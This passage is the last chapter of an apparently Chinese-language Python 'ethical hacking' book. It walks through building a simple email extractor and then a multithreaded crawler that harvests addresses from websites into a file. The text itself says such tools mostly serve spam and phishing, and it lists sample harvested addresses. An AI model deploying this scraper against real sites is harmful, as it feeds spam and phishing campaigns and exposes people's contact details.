之后，我们创建了用于操作本地网络内数据包的工具，例如 ARP 欺骗、DNS 欺骗、嗅探 HTTP 数据包以及将代码注入 HTTP 数据包。

最后，我们制作了一个高级网络扫描器项目，其中我们组装了三个主要扫描器：ARP、ICMP 和 UDP 扫描；我们利用`threading`模块来加速扫描过程，并添加了被动监控以发现不响应扫描器的设备。

# 第 6 章：从网络中提取电子邮件地址

## 构建简单的电子邮件提取器

电子邮件提取器或收集器是一种从在线和离线源提取电子邮件地址以生成大量地址列表的软件。尽管这些提取器可以服务于多种合法目的，例如营销活动或冷电子邮件，但不幸的是，它们主要用于发送垃圾邮件和网络钓鱼电子邮件。

由于网络是互联网上的主要信息来源，在本节中，您将学习如何使用 Python 构建这样的工具，使用`requests`和`requests-html`库从网页中提取电子邮件地址。我们将在下一节中创建一个更高级的多线程电子邮件蜘蛛。

由于许多网站使用 JavaScript 加载数据，而不是直接渲染 HTML 代码，我为本节选择了`requests-html`库，因为它支持 JavaScript 驱动的网站。

让我们安装`requests-html`库：

```bash
pip install requests-html
```

打开一个名为`email_harvester.py`的新文件，并导入以下内容：

```python
import re
from requests_html import HTMLSession
```

我们需要`re`模块，因为我们将使用正则表达式从 HTML 内容中提取电子邮件地址。如果您不确定什么是正则表达式，它是一个定义搜索模式的字符序列（有关详细信息，请查看此维基百科文章）。

我从这个 StackOverflow 答案中获取了最常用和最准确的电子邮件地址正则表达式：

```python
url = "https://www.randomlists.com/email-addresses"
EMAIL_REGEX = r"""(?:[a-z0-9!#$%&'*+/=?^_`{|}~-]+(?:\.[a-z0-9!#$%&'*+/=?^_`{|}~-]+)*|"(?:[\x01-\x08\x0b\x0c\x0e-\x1f\x21\x23-\x5b\x5d-\x7f]|\\[\x01-\x09\x0b\x0c\x0e-\x7f])*")@(?:(?:a-z0-9?\.)+a-z0-9?|\[(?:(?:(2(5[0-5]|[0-4][0-9])|1[0-9][0-9]|[1-9]?[0-9]))\.){3}(?:(2(5[0-5]|[0-4][0-9])|1[0-9][0-9]|[1-9]?[0-9])|[a-z0-9-]*[a-z0-9]:(?:[\x01-\x08\x0b\x0c\x0e-\x1f\x21-\x5a\x53-\x7f]|\\[\x01-\x09\x0b\x0c\x0e-\x7f])+)\])"""
```

它很长，但这是迄今为止最好的，它以通用方式定义了电子邮件地址的表达方式。

`url`字符串是我们要从中获取电子邮件地址的 URL。我正在使用一个生成随机电子邮件地址的网站（顺便说一句，它使用 Javascript 加载它们）。

让我们启动 HTML 会话，这是一个用于 cookie 持久性和连接池的可消耗会话：

```python
# 启动一个 HTTP 会话
session = HTMLSession()
```

现在让我们向 URL 发送 GET 请求：

```python
# 获取 HTTP 响应
r = session.get(url)
```

如果您确定要从中获取电子邮件地址的网站使用 JavaScript 加载大部分数据，则需要执行以下代码行：

```python
# 用于 JavaScript 驱动的网站
r.html.render()
```

这将在 Chromium 中重新加载网站，并用更新的版本替换 HTML 内容，其中 Javascript 已执行。当然，这需要一些时间。仅当网站使用 JavaScript 加载数据时，才必须执行此操作。

**注意：** 首次执行`render()`方法将自动为您下载 Chromium，因此需要一些时间。

现在我们有了 HTML 内容和电子邮件地址正则表达式，让我们从页面中提取电子邮件：

```python
for re_match in re.finditer(EMAIL_REGEX, r.html.raw_html.decode()):
    print(re_match.group())
```

`re.finditer()`方法返回一个迭代器，该迭代器遍历字符串中所有不重叠的匹配项。对于每个匹配项，迭代器返回一个匹配对象，我们使用`group()`方法访问匹配的字符串（电子邮件地址）。

响应对象的结果 HTML 位于`r.html.raw_html`中。由于它是字节类型，因此需要`decode()`将其转换回字符串。还有`r.html.html`，它等效于`raw_html`，但以字符串形式，因此不需要`decode()`。您可以自由使用任何一种。

这是我执行的结果：

```bash
$ python email_harvester.py
msherr@comcast.net
miyop@yahoo.ca
ardagna@yahoo.com
tokuhirom@att.net
atmarks@comcast.net
isotopian@live.com
hoyer@msn.com
ozawa@yahoo.com
mchugh@outlook.com
sriha@outlook.com
nonopole@sbcglobal.net
```

太棒了，只需几行代码，我们就可以从任何想要的网页中获取电子邮件地址！

在下一节中，我们将扩展此代码以构建一个爬虫，该爬虫提取所有网站 URL，在我们找到的每个页面上运行相同的代码，然后将它们保存到文本文件中。

## 构建高级电子邮件蜘蛛

在本节中，我们将制作一个更高级的电子邮件收集器。以下是我们将添加到程序中的一些主要功能：

- 我们添加一个爬虫，访问该页面上的每个链接并解析电子邮件，而不是从单个页面提取电子邮件。
- 为了防止程序无限期地爬取，我们添加一个整数参数，当爬取的链接数达到此参数时停止爬取。
- 我们使用线程同时运行多个电子邮件提取器，以利用互联网速度。
- 当爬虫产生要访问的链接以提取电子邮件时，其他线程将消费这些链接并访问它们以搜索电子邮件地址。

正如您可能已经注意到的，我们将构建的程序基于生产者-消费者问题。如果您不确定它是什么，它是一个经典的用于多线程同步的操作系统问题。

生产者生产某些东西以添加到缓冲区，消费者消费生产者制作的缓冲区中的项目。生产者和消费者必须在单独的线程上运行。

在我们的问题中，生产者是爬虫：访问给定的 URL，提取所有链接，并将它们添加到缓冲区（即队列）；这些链接是电子邮件蜘蛛（消费者）要消费的项目。

爬虫然后访问它在第一次爬取期间找到的第二个链接，并继续爬取，直到达到一定数量的爬取。

我们将有多个消费者从该队列中读取并提取电子邮件地址，这些消费者被称为电子邮件蜘蛛，并将用一个类表示。

让我们开始吧。首先，让我们安装所需的库：

```bash
pip install requests bs4 colorama
```

我们将使用`BeautifulSoup`从 HTML 页面中解析链接，使用`colorama`在控制台中以彩色打印。

打开一个名为`advanced_email_spider.py`的新 Python 文件，并导入以下内容：

```python
import re, argparse, threading, time, warnings, requests, colorama
from urllib.parse import urlparse, urljoin
from queue import Queue
warnings.filterwarnings("ignore")
from bs4 import BeautifulSoup

# 初始化 colorama 模块
colorama.init()

# 初始化一些颜色
GREEN = colorama.Fore.GREEN
GRAY = colorama.Fore.LIGHTBLACK_EX
RESET = colorama.Fore.RESET
YELLOW = colorama.Fore.YELLOW
RED = colorama.Fore.RED
```

这里没什么特别的；我们导入了必要的模块并定义了将在控制台中打印时使用的颜色。

接下来，我们定义一些程序所需的变量：

```python
EMAIL_REGEX = r"""(?:[a-z0-9!#$%&'*+=?^_`{|}~-]+(?:\.[a-z0-9!#$%&'*+/=?^_`{|}~-]+)*|"(?:[\x01-\x08\x0b\x0c\x0e-\x1f\x21\x23-\x5b\x5d-\x7f]|\\[\x01-\x09\x0b\x0c\x0e-\x7f])*")@(?:(?:a-z0-9?\.)+a-z0-9?|\[(?:(?:(2(5[0-5]|[0-4][0-9])|1[0-9][0-9]|[1-9]?[0-9]))\.){3}(?:(2(5[0-5]|[0-4][0-9])|1[0-9][0-9]|[1-9]?[0-9])|[a-z0-9-]*[a-z0-9]:(?:[\x01-\x08\x0b\x0c\x0e-\x1f\x21-\x5a\x53-\x7f]|\\[\x01-\x09\x0b\x0c\x0e-\x7f]){2,12})\])"""
# EMAIL_REGEX = r"[a-zA-Z0-9.!#$%&'*+/=?^_`{|}~-]+@[a-zA-Z0-9-]+(?:\.[a-zA-Z0-9-]{2,12})*"

# 禁止的 TLD，请随意在此处添加更多扩展名以防止它们被识别为 TLD
FORBIDDEN_TLDS = [
    "js", "css", "jpg", "png", "svg", "webp", "gz", "zip", "webm", "mp3",
    "wav", "mp4", "gif", "tar", "gz", "rar", "gzip", "tgz"
]

# URL 中禁止的扩展名列表，即'gif' URL 不会被请求
FORBIDDEN_EXTENSIONS = [
    "js", "css", "jpg", "png", "svg", "webp", "gz", "zip", "webm", "mp3",
    "wav", "mp4", "gif", "tar", "gz", "rar", "gzip", "tgz"
]

# 锁以确保互斥，一个用于输出控制台，另一个用于文件
print_lock = threading.Lock()
file_lock = threading.Lock()
```

在测试程序期间，我发现许多文件被解析为电子邮件地址，因为它们具有与电子邮件地址相同的形状。例如，我发现许多文件被解析为电子邮件，看起来像这样：`text@some-more-text.webp`。

正如您可能已经知道的，`webp`扩展名用于网络图像，而不是电子邮件地址。因此，我制作了一个列表，排除了这些扩展名（`FORBIDDEN_TLDS`）被解析为 TLD（顶级域名，例如`.com`、`.net`等）。

在爬取期间，程序还会提取不是基于文本的页面的 URL，例如指向媒体文件下载的链接。因此，我为此添加了一个类似的列表，并将其称为`FORBIDDEN_EXTENSIONS`，以防止爬取这些非文本文件。

由于我们的程序中有多个线程，为了确保互斥（mutex），我添加了两个锁，一个用于在控制台中打印，另一个用于写入输出文件（包含结果电子邮件地址）。

为了简化锁，我们需要确保线程将等待其他线程完成写入文件，以防止多个线程同时访问文件并向其中添加数据时发生数据丢失。

接下来，下面是一些用于验证 URL 和电子邮件地址的实用函数：

```python
def is_valid_email_address(email):
    """验证`email`是否为有效的电子邮件地址

    Args:
        email (str): 目标电子邮件地址。

    Returns: bool
    """
    for forbidden_tld in FORBIDDEN_TLDS:
        if email.endswith(forbidden_tld):
            # 如果电子邮件以禁止的 TLD 之一结尾，则返回 False
            return False
    if re.search(r"\..{1}$", email):
        # 如果 TLD 的长度为 1，则肯定不是电子邮件
        return False
    elif re.search(r"\..*\d+.*$", email):
        # TLD 包含数字，也不是电子邮件
        return False
    # 否则返回 true
    return True

def is_valid_url(url):
    """检查`url`是否为有效的 URL"""
    parsed = urlparse(url)
    return bool(parsed.netloc) and bool(parsed.scheme)

def is_text_url(url):
    """如果 URL 是禁止的扩展名之一，则返回 False。
    否则返回 True"""
    for extension in FORBIDDEN_EXTENSIONS:
        if url.endswith(extension):
            return False
    return True
```

尽管我们使用相对较好的正则表达式提取电子邮件，但我添加了第二层来验证电子邮件地址，并防止我之前提到的文件被解析为电子邮件地址。此外，一些错误的地址在 TLD 中包含数字，一些只有一个字符；此函数会过滤掉这些。

`is_valid_url()`函数检查 URL 是否有效；这在爬虫中很有用。而`is_text_url()`检查 URL 是否包含基于文本的内容，例如原始文本、HTML 等，它有助于从要访问的 URL 中消除基于媒体的 URL。

接下来，让我们从爬虫开始：

```python
class Crawler(threading.Thread):
    def __init__(self, first_url, delay, crawl_external_urls=False, max_crawl_urls=30):
        # 调用 Thread 类的 init 函数
        super().__init__()
        self.first_url = first_url
        self.delay = delay
        # 是否爬取比第一个 URL 中指定的域更外部的 URL
        self.crawl_external_urls = crawl_external_urls
        self.max_crawl_urls = max_crawl_urls
        # 一个字典，存储已访问的 URL 及其 HTML 内容
        self.visited_urls = {}
        # 基础 URL 的域名，不带协议
        self.domain_name = urlparse(self.first_url).netloc
        # 简单的调试消息，查看域名是否成功提取
        # print("Domain name:", self.domain_name)
        # 初始化链接集（唯一链接）
        self.internal_urls = set()
        self.external_urls = set()
        # 初始化将由电子邮件蜘蛛读取的队列
        self.urls_queue = Queue()
        # 将第一个 URL 添加到队列中
        self.urls_queue.put(self.first_url)
        # 一个计数器，指示爬虫访问的 URL 总数
        # 用于在达到`self.max_crawl_urls`时停止爬取
        self.total_urls_visited = 0
```

由于爬虫将在单独的线程中运行，我将其设为基于类的线程，这意味着继承`threading`模块中的`Thread`类，并重写`run()`方法。

在爬虫构造函数中，我们定义了一些有价值的属性：

- 爬虫要访问的第一个 URL（稍后将从命令行参数传递）。
- `delay`（以秒为单位）有助于避免使 Web 服务器过载并防止 IP 被阻止。
- 是否爬取外部 URL（相对于第一个 URL）。
- 最大爬取次数。

我们还初始化了方便的对象属性：

- 一个字典，帮助我们存储爬虫访问的 URL 及其 HTML 响应；它将对电子邮件蜘蛛很有用，以防止多次请求同一页面。
- 爬虫访问的第一个 URL 的域名，有助于确定提取的链接是外部链接还是内部链接。
- 分别用于内部和外部链接的集合。
- 这是生产者-消费者缓冲区，是 Python 内置`queue`模块中的`Queue`。爬虫将 URL 添加到此队列中，电子邮件蜘蛛将消费它们（访问它们并提取电子邮件地址）。
- 这是一个计数器，指示爬虫访问的 URL 总数。它用于在达到`max_crawl_urls`时停止爬取。

接下来，让我们创建一个方法，给定一个 URL，提取所有内部或外部链接，将它们添加到上述集合和队列中，并返回它们：

```python
    def get_all_website_links(self, url):
        """返回在`url`上找到的所有属于同一网站的 URL"""
        # `url`的所有 URL
        urls = set()
        # 发出 HTTP 请求
        res = requests.get(url, verify=False, timeout=10)
        # 构建 soup 以解析 HTML
        soup = BeautifulSoup(res.text, "html.parser")
        # 存储已访问的 URL 及其 HTML
        self.visited_urls[url] = res.text
        for a_tag in soup.findAll("a"):
            href = a_tag.attrs.get("href")
            if href == "" or href is None:
                # href 空标签
                continue
            # 如果是相对链接（不是绝对链接），则连接 URL
            href = urljoin(url, href)
            parsed_href = urlparse(href)
            # 删除 URL GET 参数、URL 片段等。
            href = parsed_href.scheme + "://" + parsed_href.netloc + parsed_href.path
            if not is_valid_url(href):
                # 不是有效的 URL
                continue
            if href in self.internal_urls:
                # 已在集合中
                continue
            if self.domain_name not in href:
                # 外部链接
                if href not in self.external_urls:
                    # 调试消息，查看外部链接时
                    # print(f"{GRAY}[!] External link: {href}{RESET}")
                    # 外部链接，添加到外部 URL 集合
                    self.external_urls.add(href)
                    if self.crawl_external_urls:
                        # 如果允许外部链接提取电子邮件，
                        # 将它们放入队列
                        self.urls_queue.put(href)
                    continue
            # 调试消息，查看内部链接时
            # print(f"{GREEN}[*] Internal link: {href}{RESET}")
            # 将新 URL 添加到 urls、队列和内部 URL 中
            urls.add(href)
            self.urls_queue.put(href)
            self.internal_urls.add(href)
        return urls
```

这是爬虫将用于从 URL 中提取链接的主要方法。请注意，在发出请求后，我们将目标 URL 的响应 HTML 存储在`visited_urls`对象属性中；然后我们将提取的链接添加到队列和其他集合中。

您可以查看此在线教程以获取有关此函数的更多信息。

接下来，我们创建`crawl()`方法：

```python
    def crawl(self, url):
        """爬取网页并提取所有链接。
        您将在`self.external_urls`和`self.internal_urls`属性中找到所有链接。"""
        # 如果 URL 不是文本文件，即不是 HTML、PDF、文本等。
        # 那么直接返回，不爬取，因为它是不必要的下载
        if not is_text_url(url):
            return
        # 增加访问的 URL 数量
        self.total_urls_visited += 1
        with print_lock:
            print(f"{YELLOW}[*] Crawling: {url}{RESET}")
        # 从 URL 中提取所有链接
        links = self.get_all_website_links(url)
        for link in links:
            # 如果 max_crawl_urls 尚未达到，则爬取每个提取的链接
            if self.total_urls_visited > self.max_crawl_urls:
                break
            self.crawl(link)
        # 简单的延迟，以避免服务器过载并导致其阻止我们的 IP
        time.sleep(self.delay)
```

首先，我们检查它是否是文本 URL。如果不是，我们直接返回，不爬取页面，因为它是不可读的，并且不会包含链接。

其次，我们使用`get_all_website_links()`方法获取所有链接，然后对每个链接递归调用`crawl()`方法，直到达到`max_crawl_urls`。

接下来，让我们创建`run()`方法，该方法简单地调用`crawl()`：

```python
    def run(self):
        # 运行线程将开始爬取传递的第一个 URL
        self.crawl(self.first_url)
```

太棒了，现在我们完成了生产者，让我们深入了解`EmailSpider`类（即消费者）：

```python
class EmailSpider:
    def __init__(self, crawler: Crawler, n_threads=20, output_file="extracted-emails.txt"):
        self.crawler = crawler
        # 包含提取的 URL 的集合
        self.extracted_emails = set()
        # 线程数
        self.n_threads = n_threads
        self.output_file = output_file
```

`EmailSpider`类将运行多个线程；因此，我们传递爬虫和要生成的线程数。

我们还创建了`extracted_emails`集合，其中包含我们提取的电子邮件地址。

接下来，让我们创建一个方法，该方法接受 URL 作为参数并返回提取的电子邮件列表：

```python
    def get_emails_from_url(self, url):
        # 如果 URL 以我们不感兴趣的扩展名结尾，
        # 返回一个空集
        if not is_text_url(url):
            return set()
        # 如果 URL 未被爬虫访问，则获取 HTTP 响应
        if url not in self.crawler.visited_urls:
            try:
                with print_lock:
                    print(f"{YELLOW}[*] Getting Emails from {url}{RESET}")
                r = requests.get(url, verify=False, timeout=10)
            except Exception as e:
                with print_lock:
                    print(e)
                return set()
            else:
                text = r.text
        else:
            # 如果 URL 已被爬虫访问，
            # 则直接获取响应 HTML，无需再次请求
            text = self.crawler.visited_urls[url]
        emails = set()
        try:
            # 我们使用 finditer()来查找多个电子邮件地址（如果可用）
            for re_match in re.finditer(EMAIL_REGEX, text):
                email = re_match.group()
                # 如果是有效的电子邮件地址，则将其添加到我们的集合中
                if is_valid_email_address(email):
                    emails.add(email)
        except Exception as e:
            with print_lock:
                print(e)
            return set()
        # 返回电子邮件集合
        return emails
```

上述函数的核心实际上是我们之前制作的简单版本电子邮件提取器的代码。

我们添加了一个条件来检查爬虫是否已经访问了该 URL。如果是，我们只需检索 HTML 响应并继续提取页面上的电子邮件地址。

如果爬虫没有访问该 URL，我们再次发出 HTTP 请求，超时时间为 10 秒，并将`verify`设置为`False`以不验证 SSL，因为这需要时间。您可以根据自己的偏好和互联网条件编辑超时时间。

使用正则表达式解析电子邮件后，我们使用之前定义的`is_valid_email_address()`函数再次检查它，以防止我在程序测试期间遇到的一些误报。

接下来，我们创建一个包装方法，该方法从爬虫对象的队列中获取 URL，使用上述方法提取电子邮件，然后将它们写入传递给`EmailSpider`类构造函数的输出文件：

```python
    def scan_urls(self):
        while True:
            # 从 URL 队列中获取 URL
            url = self.crawler.urls_queue.get()
            # 从响应 HTML 中提取电子邮件
            emails = self.get_emails_from_url(url)
            for email in emails:
                with print_lock:
                    print("[+] Got email:", email, "from url:", url)
                if email not in self.extracted_emails:
                    # 如果提取的电子邮件不在已提取的电子邮件集合中
                    # 将其添加到集合中并打印到输出文件
                    with file_lock:
                        with open(self.output_file, "a") as f:
                            print(email, file=f)
                    self.extracted_emails.add(email)
            # 该队列项的任务完成
            self.crawler.urls_queue.task_done()
```

请注意，它在一个无限的`while`循环中。不用担心，因为它将在单独的守护线程中运行，这意味着一旦主线程退出，此线程将停止运行。

让我们创建此类的`run()`方法，该方法生成调用`scan_urls()`方法的线程：

```python
    def run(self):
        for t in range(self.n_threads):
            # 生成 self.n_threads 个线程来运行 self.scan_urls
            t = threading.Thread(target=self.scan_urls)
            # 守护线程
            t.daemon = True
            t.start()
        # 等待队列清空
        self.crawler.urls_queue.join()
        print(f"[+] A total of {len(self.extracted_emails)} emails were extracted & saved.")
```

我们根据传递给此对象的指定线程数生成线程；这些是守护线程，这意味着一旦主线程完成，它们将停止运行。

此`run()`方法将在主线程上运行。生成线程后，我们等待队列清空，以便主线程完成；因此，守护线程将停止运行，程序将关闭。

接下来，我添加了一个简单的统计跟踪器（它也是一个守护线程），每五秒打印一些关于爬虫和当前活动线程的统计信息：

```python
def track_stats(crawler: Crawler):
    # 每 5 秒打印一些关于爬虫和活动线程的统计信息，
    # 请根据自己的需要调整
    while is_running:
        with print_lock:
            print(f"{RED}[+] Queue size: {crawler.urls_queue.qsize()}{RESET}")
            print(f"{GRAY}[+] Total Extracted External links: {len(crawler.external_urls)}{RESET}")
            print(f"{GREEN}[+] Total Extracted Internal links: {len(crawler.internal_urls)}{RESET}")
            print(f"[*] Total threads running: {threading.active_count()}")
        time.sleep(5)

def start_stats_tracker(crawler: Crawler):
    # 包装函数，用于在单独的守护线程中生成上述函数
    t = threading.Thread(target=track_stats, args=(crawler,))
    t.daemon = True
    t.start()
```

最后，让我们使用`argparse`模块解析命令行参数，并将其相应地传递给我们构建的类：

```python
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Advanced Email Spider")
    parser.add_argument("url", help="开始爬取和提取电子邮件地址的 URL")
    parser.add_argument("-m", "--max-crawl-urls",
                        help="要爬取的最大 URL 数，默认为 30。",
                        type=int, default=30)
    parser.add_argument("-t", "--num-threads",
                        help="从各个页面提取电子邮件的线程数。默认为 10",
                        type=int, default=10)
    parser.add_argument("--crawl-external-urls",
                        help="是否爬取指定域的外部 URL",
                        action="store_true")
    parser.add_argument("--crawl-delay",
                        help="爬取延迟（秒），有助于避免使 Web 服务器过载",
                        type=float, default=0.01)
    # 解析命令行参数
    args = parser.parse_args()
    url = args.url
    # 设置全局变量，指示程序是否仍在运行
    # 有助于跟踪器在主线程停止时停止运行
    is_running = True
    # 初始化爬虫并立即开始爬取
    crawler = Crawler(url, max_crawl_urls=args.max_crawl_urls, delay=args.crawl_delay,
                      crawl_external_urls=args.crawl_external_urls)
    crawler.start()
    # 给爬虫一些时间来填充队列
    time.sleep(5)
    # 启动统计跟踪器，每 5 秒打印一些统计信息
    start_stats_tracker(crawler)
    # 启动从爬虫的 URL 队列中读取的电子邮件蜘蛛
    email_spider = EmailSpider(crawler, n_threads=args.num_threads)
    email_spider.run()
    # 设置全局变量，以便跟踪器停止运行
    is_running = False
```

从命令行传递了五个主要参数，前面已经解释过。

我们通过初始化爬虫并启动爬虫线程来启动程序。之后，我们给它一些时间来生成一些链接（休眠五秒似乎是一个简单的解决方案）到队列中。然后，我们启动跟踪器和电子邮件蜘蛛。

在电子邮件蜘蛛的`run()`方法返回后，我们将`is_running`设置为`False`，以便跟踪器退出循环。

## 运行代码

我尝试从多个地方使用不同的参数运行程序。以下是其中之一：

```bash
python advanced_email_spider.py https://en.wikipedia.org/wiki/Python_(programming_language) -m 10 -t 20 --crawl-external-urls --crawl-delay 0.1
```

我指示蜘蛛从定义 Python 编程语言的 Wikipedia 页面开始，只爬取十个页面，生成 20 个消费者，爬取之间延迟 0.1 秒，并允许爬取 Wikipedia 以外的外部 URL。以下是输出：

![](img/image-g56836dg.jpg)

该程序将打印几乎所有内容；爬取的 URL、提取的电子邮件以及蜘蛛用于获取电子邮件的目标 URL。跟踪器还每 5 秒打印一次您在上面看到的有价值的信息（以彩色显示）。

运行 10 分钟后，令人惊讶的是，该程序从超过 4700 个 URL 中提取了 414 个电子邮件地址，其中大多数是不应包含任何电子邮件地址的 Wikipedia 页面。

请注意，爬虫可能会在同一个域名上生成大量链接，这意味着蜘蛛将使该服务器过载，因此可能会阻止您的 IP 地址。

有许多方法可以防止这种情况；最简单的方法是在蜘蛛上生成更少的线程，例如五个，或者在蜘蛛上添加延迟（因为当前延迟仅在爬虫上）。

此外，如果您传递给程序的第一个 URL 响应缓慢，您可能无法成功爬取它，因为当前程序在生成电子邮件收集器线程之前会休眠 5 秒。如果消费者在队列中找不到任何链接，它们将直接退出；因此，您将不会提取任何内容。因此，当服务器较慢时，您可以增加秒数。

另一个问题是其他扩展名不是基于文本的，并且不在`FORBIDDEN_EXTENSIONS`列表中。蜘蛛将下载它们，这可能会减慢您的程序速度并下载不必要的文件。

我遇到过程序挂起几分钟（甚至可能几小时，取决于您的互联网连接速度）的情况，下载了一个 1GB 以上的文件，结果发现是一个 ZIP 文件，被爬虫解压到某个地方。在我经历过这种情况后，我决定将此扩展名添加到列表中。因此，我邀请您将更多扩展名添加到此列表中，以使程序在此类情况下更加健壮。

就是这样！您现在已经成功地从头开始使用 Python 构建了一个电子邮件蜘蛛！如果您从这个程序中学到了任何东西，那么您肯定正朝着目标迈出正确的一步！

## 结论

在本章中，我们首先制作了一个简单的电子邮件提取器。然后，我们向脚本添加了更复杂的代码，使其能够爬取网站并使用 Python 线程提取电子邮件地址。

恭喜！您已经完成了最后一章，希望也是整本书！您始终可以通过此链接或此 GitHub 存储库访问整本书的文件。

在本书中，我们涵盖了使用 Python 进行道德黑客的各种主题。从信息收集脚本到构建恶意软件，如键盘记录器和反向 shell。之后，我们制作了离线和在线密码破解器。然后，我们了解了如何通过从文件中提取有价值的元数据、从 Chrome 浏览器中提取密码和 Cookie，甚至在图像中隐藏秘密数据来进行数字取证调查。接下来，我们探索了 Scapy 库的功能，并使用它构建了许多工具。最后，我们构建了一个高级电子邮件蜘蛛，它可以爬取网页并查找电子邮件地址。

完成本书后，我邀请您修改代码以满足您的需求。例如，您可以使用本书中涵盖的一些有用函数和脚本来构建更高级的程序，以自动化您想要做的事情。
